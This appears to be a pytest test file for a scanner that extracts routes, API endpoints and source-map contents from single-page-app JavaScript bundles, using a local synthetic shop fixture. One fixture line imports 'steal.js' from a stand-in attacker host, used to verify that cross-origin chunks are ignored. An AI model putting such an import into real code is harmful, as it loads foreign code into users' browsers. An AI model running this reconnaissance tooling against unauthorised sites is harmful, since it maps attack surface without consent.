"""Wave8 JUICE lane: real frontend-bundle route extraction (clean-room).

Synthetic minified-ish SPA fixture only: webpack runtime chunk map,
Angular-style relative route table with lazy loadComponent chunk,
service classes holding API bases in ``this.host`` (reused name across
classes), split/concatenated/template URL construction, a source map
whose original sources carry extra surface, and bundle hints
(``ftp/legal.md``, bare ``security.txt``) that expand to well-known
candidates verified against a soft-404 SPA shell. Cold = only the
index page is in the downloaded surface. All servers bind 127.0.0.1.
"""

from __future__ import annotations

import base64
import json
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse

import pytest

from app.models import FileResult, RipperSettings, RipReport
from app.scanners.endpoints import EndpointScanner

INDEX = """<html><head><title>shop</title><base href="/">
<script src="/static/polyfills.111.js"></script>
<script src="/static/vendor.222.js"></script>
<link rel="modulepreload" href="/static/chunk-vendor.js">
<script type="module" src="/static/main.abc.js"></script>
</head><body><app-root></app-root></body></html>"""

# Minified-ish main bundle. Route/API surface exists ONLY here and in
# the chunks/map it references -- never in the index.
MAIN_BUNDLE = r"""
var __webpack_require__={};__webpack_require__.p="/static/";
__webpack_require__.u=function(e){return"js/"+e+"."+{101:"aa11",102:"bb22"}[e]+".chunk.js"};
function lazy(e){return __webpack_require__.e(e)}
const routes=[{path:"search",component:S},{path:"score-board",component:B},
{path:"privacy-security",children:[{path:"change-password",component:C},
{path:"data-export",component:D}]},
{path:"administration",loadComponent:()=>import("./chunk-admin.js").then(m=>m.Admin)},
{path:"**",redirectTo:"search"},{path:"",redirectTo:"search"}];
class ProductService{constructor(e){this.http=e;this.hostServer=env.hostServer;
this.host=this.hostServer+"/rest/products"}
search(e){return this.http.get(this.host+"/search?q="+encodeURIComponent(e))}}
class AdminService{constructor(e){this.http=e;this.hostServer=env.hostServer;
this.host=this.hostServer+"/rest/admin"}
version(){return this.http.get(this.host+"/application-version")}}
class UserService{constructor(e){this.http=e;this.hostServer=env.hostServer;
this.host=this.hostServer+"/api/Users"}
list(){return this.http.get(this.host)}
create(e){return this.http.post(this.host+"/",e)}}
class SessionService{constructor(e){this.http=e;this.hostServer=env.hostServer}
whoami(){return this.http.get(`${this.hostServer}/rest/user/whoami`)}}
async function checkout(basketId,coupon){
const checkoutUrl="/rest/basket/"+basketId+"/checkout";
return fetch(checkoutUrl,{method:"POST",headers:{"Content-Type":"application/json"},
body:JSON.stringify({coupon})})}
const challengesPath="api/Challenges";
const tpl={href:"ftp/legal.md",terms:"security.txt",robots:"robots.txt",
oidc:"openid-configuration"};
function receipt(id){return `${env.hostServer}/ftp/order_${id}.pdf`}
const evil=()=>import("https://evil.example.net/steal.js");
//# sourceMappingURL=main.abc.js.map
"""

# Webpack lazy chunks: only reachable via the runtime chunk map.
CHUNK_101 = r"""
class ChatService{constructor(e){this.http=e;this.host=env.hostServer+"/rest/chatbot"}
ask(e){return this.http.post(this.host+"/respond",{query:e})}}
"""
CHUNK_102 = r"""
class WalletService{constructor(e){this.http=e;this.hostServer=env.hostServer}
balance(){return this.http.get(this.hostServer+"/rest/wallet/balance")}}
"""
# Angular lazy route chunk: only reachable via loadComponent import().
CHUNK_ADMIN = r"""
export class Admin{constructor(e){this.http=e;this.host=env.hostServer+"/api/admin"}
config(){return this.http.get(this.host+"/configuration")}}
"""
POLYFILLS = "/* polyfills */ var p=1;"
VENDOR = "/* vendor */ var v=1;"
CHUNK_VENDOR = "/* vendor chunk */ var c=1;"

# Source map: original sources carry surface absent from the bundle.
SOURCE_MAP = json.dumps({
    "version": 3,
    "file": "main.abc.js",
    "sources": ["webpack://shop/src/app/hidden/hidden.component.ts"],
    "sourcesContent": [
        "export const hiddenRoutes=[{path:'hidden-admin',component:H}];\n"
        "class HiddenService{constructor(private http:any){}\n"
        "cfg(){return this.http.get(this.hostServer+'/rest/secret-config')}}",
    ],
    "names": [],
    "mappings": "AAAA",
})

FILES = {
    "/": (INDEX, "text/html"),
    "/static/main.abc.js": (MAIN_BUNDLE, "text/javascript"),
    "/static/polyfills.111.js": (POLYFILLS, "text/javascript"),
    "/static/vendor.222.js": (VENDOR, "text/javascript"),
    "/static/chunk-vendor.js": (CHUNK_VENDOR, "text/javascript"),
    "/static/js/101.aa11.chunk.js": (CHUNK_101, "text/javascript"),
    "/static/js/102.bb22.chunk.js": (CHUNK_102, "text/javascript"),
    "/static/chunk-admin.js": (CHUNK_ADMIN, "text/javascript"),
    "/static/main.abc.js.map": (SOURCE_MAP, "application/json"),
    "/ftp/": ("<html><body><h1>Index of /ftp</h1>"
              "<a href='legal.md'>legal.md</a></body></html>", "text/html"),
    "/ftp/legal.md": ("# Terms\n", "text/markdown"),
    "/.well-known/security.txt": ("Contact: mailto:sec@example.invalid\n",
                                  "text/plain"),
    "/.well-known/openid-configuration": ('{"issuer":"http://127.0.0.1"}',
                                          "application/json"),
}


class _Handler(BaseHTTPRequestHandler):
    hits = None

    def log_message(self, *a):
        pass

    def do_GET(self):
        p = urlparse(self.path).path
        if self.hits is not None:
            self.hits[p] = self.hits.get(p, 0) + 1
        body, ctype = FILES.get(p, (INDEX, "text/html"))  # SPA soft-404 shell
        raw = body.encode()
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)


@pytest.fixture()
def server():
    _Handler.hits = {}
    srv = ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    yield f"http://127.0.0.1:{srv.server_address[1]}"
    srv.shutdown()


def _settings(base, **kw):
    return RipperSettings(url=base, authorized=True, **kw)


def _endpoint_map(result):
    out = {}
    for f in result.findings:
        if f.category == "endpoints":
            out.setdefault(f.title, []).append(f)
    return out


def _cold_scan(server, tmp_path):
    index = tmp_path / "index.html"
    index.write_text(INDEX)
    report = RipReport(url=server + "/", files=[FileResult(
        url=server + "/", status=200, local_path=str(index),
        content_type="text/html")])
    result = EndpointScanner(
        report, _settings(server + "/"), fetch_discovered=True).scan()
    return _endpoint_map(result)


# ---------------------------------------------------------------------------
# Cold SPA discovery from the real bundle shape
# ---------------------------------------------------------------------------

def test_cold_bundle_routes_and_api_surface(server, tmp_path):
    eps = _cold_scan(server, tmp_path)
    # Angular relative route table (no leading slash in bundle).
    for route in ("/search", "/score-board", "/administration",
                  "/privacy-security/change-password",
                  "/privacy-security/data-export"):
        assert route in eps, (route, sorted(eps))
        assert any(f.metadata.get("method") == "ROUTE" for f in eps[route])
    assert "/**" not in eps
    # this.host constant propagation, nearest assignment wins per class.
    search = [f for f in eps.get("/rest/products/search", [])
              if f.metadata.get("method") == "GET"]
    assert search and "q" in (search[0].metadata.get("params") or []), sorted(eps)
    assert "/rest/admin/application-version" in eps, sorted(eps)
    assert "/rest/admin/search" not in eps  # cross-class host bleed
    users = {f.metadata.get("method") for f in eps.get("/api/Users", [])}
    users |= {f.metadata.get("method") for f in eps.get("/api/Users/", [])}
    assert {"GET", "POST"} <= users, eps.keys()
    # Template literal on a base var + split-concat variable URL.
    assert "/rest/user/whoami" in eps, sorted(eps)
    checkout = [f for t, fs in eps.items() if "checkout" in t for f in fs]
    assert checkout and any(
        f.metadata.get("method") == "POST" for f in checkout), sorted(eps)
    # Relative API literal without leading slash.
    assert "/api/Challenges" in eps, sorted(eps)
    # Concat fragments of host+path expressions are not endpoints.
    for fragment in ("/application-version", "/checkout", "/respond",
                     "/configuration", "/search?q="):
        assert fragment not in eps, (fragment, sorted(eps))


def test_cold_webpack_and_lazy_chunks_fetched(server, tmp_path):
    eps = _cold_scan(server, tmp_path)
    # Only reachable through the webpack runtime chunk-filename map.
    assert _Handler.hits.get("/static/js/101.aa11.chunk.js", 0) >= 1
    assert _Handler.hits.get("/static/js/102.bb22.chunk.js", 0) >= 1
    assert "/rest/chatbot/respond" in eps, sorted(eps)
    assert "/rest/wallet/balance" in eps, sorted(eps)
    # Only reachable through loadComponent dynamic import.
    assert _Handler.hits.get("/static/chunk-admin.js", 0) >= 1
    assert "/api/admin/configuration" in eps, sorted(eps)
    # Cross-origin chunk never fetched or recorded.
    assert not any("evil.example.net" in t for t in eps)
    # Bounded: index scripts + chunks + map + hint probes stay small.
    js_hits = sum(v for k, v in _Handler.hits.items() if k.endswith(".js"))
    assert js_hits <= 12, _Handler.hits


def test_cold_source_map_ingestion(server, tmp_path):
    eps = _cold_scan(server, tmp_path)
    assert _Handler.hits.get("/static/main.abc.js.map", 0) >= 1
    # Surface that exists only in the map's original sources.
    assert "/rest/secret-config" in eps, sorted(eps)
    assert "/hidden-admin" in eps, sorted(eps)


def test_cold_well_known_hint_expansion_verified(server, tmp_path):
    eps = _cold_scan(server, tmp_path)
    # ftp/legal.md hint -> file + parent dir, both real on the server.
    assert "/ftp/legal.md" in eps, sorted(eps)
    assert "/ftp/" in eps, sorted(eps)
    # Bare security.txt / openid-configuration hints -> /.well-known/*.
    assert "/.well-known/security.txt" in eps, sorted(eps)
    assert "/.well-known/openid-configuration" in eps, sorted(eps)
    # robots.txt hinted but the server answers the SPA shell: the
    # soft-404 baseline must reject it, not record a phantom.
    assert "/robots.txt" not in eps, sorted(eps)


# ---------------------------------------------------------------------------
# Pure bundle-analysis units
# ---------------------------------------------------------------------------

def test_webpack_chunk_map_variants():
    from app.bundle_discovery import extract_chunk_refs
    name_hash = (
        '__webpack_require__.p="/";'
        '__webpack_require__.u=e=>"static/js/"+'
        '({12:"admin",34:"chat"}[e]||e)+"."+'
        '{12:"a1b2",34:"c3d4"}[e]+".chunk.js";')
    refs = extract_chunk_refs(name_hash)
    assert "/static/js/admin.a1b2.chunk.js" in refs, refs
    assert "/static/js/chat.c3d4.chunk.js" in refs, refs

    vite = ('const __vite__mapDeps=(i,m=__vite__mapDeps,'
            'd=(m.f||(m.f=["assets/Home-abc.js","assets/Home-def.css",'
            '"assets/About-ghi.js"])))=>i.map(i=>d[i]);')
    refs = extract_chunk_refs(vite)
    assert "assets/Home-abc.js" in refs and "assets/About-ghi.js" in refs
    assert not any(r.endswith(".css") for r in refs)

    esbuild = 'const a=()=>import("./chunk-XYZ.js");'
    assert "./chunk-XYZ.js" in extract_chunk_refs(esbuild)


def test_bundle_constant_propagation_nearest_assignment():
    from app.bundle_discovery import analyze_bundle
    surface = analyze_bundle(MAIN_BUNDLE, source="main.abc.js")
    calls = {(c["method"], c["path"]) for c in surface.api_calls}
    assert ("GET", "/rest/products/search") in calls, calls
    assert ("GET", "/rest/admin/application-version") in calls, calls
    assert ("GET", "/api/Users") in calls, calls
    assert ("POST", "/api/Users/") in calls, calls
    assert "/search" in surface.routes
    assert "/privacy-security/change-password" in surface.routes
    assert "main.abc.js.map" in surface.source_map_refs
    assert "/ftp/" in surface.well_known_candidates
    assert "/.well-known/security.txt" in surface.well_known_candidates


def test_inline_data_source_map_decoded():
    from app.bundle_discovery import analyze_bundle
    encoded = base64.b64encode(SOURCE_MAP.encode()).decode()
    bundle = ("var x=1;\n//# sourceMappingURL=data:application/json;"
              f"base64,{encoded}\n")
    surface = analyze_bundle(bundle)
    assert surface.inline_source_maps, "inline map not decoded"
    doc = json.loads(surface.inline_source_maps[0])
    assert doc["sources"]


def test_client_discovery_merges_bundle_surface():
    from app.client_discovery import analyze_client_code, analyze_source_map
    surface = analyze_client_code(MAIN_BUNDLE, source="main.abc.js")
    assert "/search" in surface.routes
    calls = {(c["method"], c["path"]) for c in surface.api_calls}
    assert ("GET", "/rest/products/search") in calls, calls
    map_surface = analyze_source_map(SOURCE_MAP, source="main.abc.js.map")
    assert "/hidden-admin" in map_surface.routes
    map_calls = {(c["method"], c["path"]) for c in map_surface.api_calls}
    assert ("GET", "/rest/secret-config") in map_calls, map_calls


def test_downloaded_source_map_file_scanned(server, tmp_path):
    bundle = tmp_path / "main.abc.js"
    bundle.write_text(MAIN_BUNDLE)
    smap = tmp_path / "main.abc.js.map"
    smap.write_text(SOURCE_MAP)
    report = RipReport(url=server, files=[
        FileResult(url=server + "/static/main.abc.js", status=200,
                   local_path=str(bundle), content_type="text/javascript"),
        FileResult(url=server + "/static/main.abc.js.map", status=200,
                   local_path=str(smap), content_type="application/json"),
    ])
    eps = _endpoint_map(EndpointScanner(report, _settings(server)).scan())
    assert "/rest/secret-config" in eps, sorted(eps)
    assert "/search" in eps, sorted(eps)
